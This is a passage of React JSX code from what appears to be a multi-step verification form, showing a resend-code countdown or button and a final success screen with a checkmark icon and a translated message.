                  ? <p className="text-xs text-[#A8A298]/60">{L.resendIn} <span translate="no" className="text-[#F5A623] font-mono">{countdown}s</span></p>
                  : <button onClick={handleResend} className="text-xs text-[#F5A623] hover:underline">🔄 {L.resend}</button>}
              </div>
            </div>
            );
          })()}

          {/* ── Step 6: Done ── */}
          {step === 'done' && (
            <div className="py-14 text-center">
              <div className="w-20 h-20 mx-auto mb-6 rounded-full bg-gradient-to-br from-[#F5A623] to-[#FF6B2B] flex items-center justify-center gold-glow">
                <svg className="w-10 h-10 text-[#0A0A0B]" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={3}><path strokeLinecap="round" strokeLinejoin="round" d="M5 13l4 4L19 7" /></svg>
              </div>
              <h3 className="text-2xl font-bold shimmer-text mb-2">{L.doneTitle}</h3>
              <p className="text-[#A8A298] text-sm">{t.success.message}</p>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
